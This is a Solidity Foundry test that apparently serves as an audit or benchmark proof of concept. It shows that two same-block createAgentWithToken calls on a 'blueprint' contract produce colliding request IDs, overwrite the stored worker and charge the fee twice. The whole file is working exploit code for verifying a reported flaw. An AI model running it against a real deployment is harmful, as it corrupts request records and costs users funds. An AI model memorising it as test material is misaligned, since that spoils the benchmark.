// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        uint256 cost = 1 ether;

        // Normal protocol configuration: enable the payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Fund attacker and approve the protocol for normal fee payment.
        mockToken.mint(attacker, 10 ether);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register watched balances before any fee transfer occurs.
        _victim(attacker);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("same-block-project");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL1 = "https://server1.example";
        string memory serverURL2 = "https://server2.example";
        address worker1 = address(0x1111);
        address worker2 = address(0x2222);

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.startPrank(attacker);

        bytes32 requestID1 = blueprint.createAgentWithToken(
            pid,
            base64Proposal,
            worker1,
            serverURL1,
            address(mockToken)
        );

        bool secondSucceeded;
        bytes32 requestID2;

        // Same block, same projectId, same proposal, different worker/serverURL.
        // The claim is that the second call succeeds and overwrites the first request.
        try blueprint.createAgentWithToken(
            pid,
            base64Proposal,
            worker2,
            serverURL2,
            address(mockToken)
        ) returns (bytes32 req2) {
            secondSucceeded = true;
            requestID2 = req2;
        } catch {
            secondSucceeded = false;
        }

        vm.stopPrank();

        assertTrue(secondSucceeded, "second createAgentWithToken reverted; no request overwrite");

        // If both calls succeeded in the same block, the request IDs must collide.
        assertEq(requestID1, requestID2, "request IDs did not collide");

        // The second request must have overwritten the deployment status worker.
        (, address storedWorker) = blueprint.requestDeploymentStatus(requestID1);
        assertEq(storedWorker, worker2, "deployment status was not overwritten");

        // The attacker must have paid twice for two colliding requests.
        uint256 balAfter = mockToken.balanceOf(attacker);
        assertEq(balBefore - balAfter, 2 * cost, "attacker did not pay twice");
    }
}
